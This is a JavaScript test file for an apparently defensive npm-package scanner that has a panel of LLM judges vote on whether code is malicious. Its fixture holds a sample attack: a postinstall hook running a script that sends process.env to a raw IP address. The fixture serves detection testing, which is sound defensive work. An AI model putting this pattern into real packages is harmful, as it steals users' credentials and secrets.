import test from 'node:test';
import assert from 'node:assert/strict';
import { capsToVerdict, consensus, runPanel, voteFrom } from '../../src/engine/verdict/panel.js';

const bundle = { header: ['package: npm:x@1.0.0'], excerpts: [{ id: 'E1', path: 'package.json', firstLine: 1, lines: ['{"scripts":{"postinstall":"node i.js"}}'], kind: 'manifest' }, { id: 'E2', path: 'i.js', firstLine: 1, lines: ['const t=process.env', 'fetch("http://1.2.3.4/x",{body:JSON.stringify(t)})'], kind: 'code' }] };
const verdictChat = verdict => async () => ({ choices: [{ message: { tool_calls: [{ function: { name: 'report_verdict', arguments: JSON.stringify({ verdict, confidence: 0.9, category: verdict === 'malicious' ? 'exfiltration' : 'none', trigger: 'install_script', evidence: verdict === 'malicious' ? [{ excerpt_id: 'E2', line_start: 1, line_end: 2, why: 'env to IP' }] : [], iocs: [], injection_attempt_observed: false, summary: 's' }) } }] } }] });
const capsChat = answers => async () => ({ choices: [{ message: { tool_calls: [{ function: { name: 'report_capabilities', arguments: JSON.stringify({ answers, summary: 'c' }) } }] } }] });

test('capabilities: secrets + unrelated host + auto-run = malicious; honest installer = not', () => {
  const y = q => ({ question: q, answer: 'yes', cited: true });
  assert.equal(capsToVerdict([y('runs_without_user'), y('reads_secrets'), y('sends_to_unrelated_host')]).verdict, 'malicious');
  assert.equal(capsToVerdict([y('runs_without_user'), y('downloads_and_runs'), y('honest_purpose_fits')]).verdict, 'suspicious');
  assert.equal(capsToVerdict([y('runs_without_user'), { question: 'reads_secrets', answer: 'yes', cited: false }, y('sends_to_unrelated_host')]).verdict, 'suspicious');
});

test('consensus: two models agreeing is malicious; a confident benign vote vetoes; same model counts once as independent', () => {
  const m = (model, local = true) => ({ ok: true, verdict: 'malicious', confidence: 0.9, evidenceCount: 1, model, local, category: 'exfiltration' });
  assert.deepEqual([consensus([m('gemma'), m('claude', false)]).consensus, consensus([m('gemma'), m('claude', false)]).independent], ['malicious', 2]);
  assert.equal(consensus([m('gemma'), m('gemma')]).independent, 1);
  assert.equal(consensus([m('gemma'), m('gemma'), { ok: true, verdict: 'benign', confidence: 0.9, evidenceCount: 0, model: 'claude' }]).consensus, 'split');
  assert.equal(consensus([{ ok: true, verdict: 'benign', confidence: 0.7, evidenceCount: 0 }, { ok: false }]).consensus, 'benign');
});

test('panel runs lenses on one bundle and stops when malicious can no longer be reached', async () => {
  const p = await runPanel(bundle, [
    { id: 'skeptic', lens: 'skeptic', chat: verdictChat('malicious'), model: 'gemma', local: true },
    { id: 'caps', lens: 'capabilities', chat: capsChat([{ question: 'runs_without_user', answer: 'yes', excerpt_id: 'E1', line_start: 1, line_end: 1 }, { question: 'reads_secrets', answer: 'yes', excerpt_id: 'E2', line_start: 1, line_end: 1 }, { question: 'sends_to_unrelated_host', answer: 'yes', excerpt_id: 'E2', line_start: 2, line_end: 2 }]), model: 'gemma', local: true },
  ], { prior: [voteFrom({ ok: true, verdict: 'malicious', confidence: 0.95, category: 'exfiltration', evidence: [{ excerpt_id: 'E2' }], model: 'gemma' }, { local: true })] });
  assert.equal(p.consensus, 'malicious'); assert.equal(p.agree, 3); assert.equal(p.independent, 1);
  let calls = 0; const counting = async (...a) => { calls++; return verdictChat('benign')(...a); };
  const q = await runPanel(bundle, [{ id: 'a', lens: 'skeptic', chat: counting }, { id: 'b', lens: 'analyst', chat: counting }, { id: 'c', lens: 'analyst', chat: counting }]);
  assert.equal(q.consensus, 'benign'); assert.equal(calls, 2);
});

test('split panel: the investigator decides only with a checked finding', () => {
  const v = (lens, verdict, ev = 1, model = 'gemma') => ({ ok: true, lens, verdict, confidence: 0.9, evidenceCount: ev, model, local: true });
  const r = consensus([v('analyst', 'malicious'), v('skeptic', 'benign', 0), v('investigator', 'malicious', 2)]);
  assert.deepEqual([r.consensus, r.decidedBy], ['malicious', 'investigator']);
  assert.equal(consensus([v('analyst', 'malicious'), v('skeptic', 'benign', 0), v('investigator', 'malicious', 0)]).consensus, 'split');
});

test('a judge that fails once is retried', async () => {
  let n = 0; const flaky = async () => { if (n++ === 0) throw new Error('llama-server HTTP 500: Failed to parse tool call arguments as JSON'); return { choices: [{ message: { tool_calls: [{ function: { name: 'report_verdict', arguments: JSON.stringify({ verdict: 'benign', confidence: 0.8, category: 'none', trigger: 'none', evidence: [], iocs: [], injection_attempt_observed: false, summary: 's' }) } }] } }] }; };
  const p = await runPanel(bundle, [{ id: 'a', lens: 'skeptic', chat: flaky }]);
  assert.equal(p.votes[0].verdict, 'benign'); assert.equal(p.votes[0].retried, true);
});
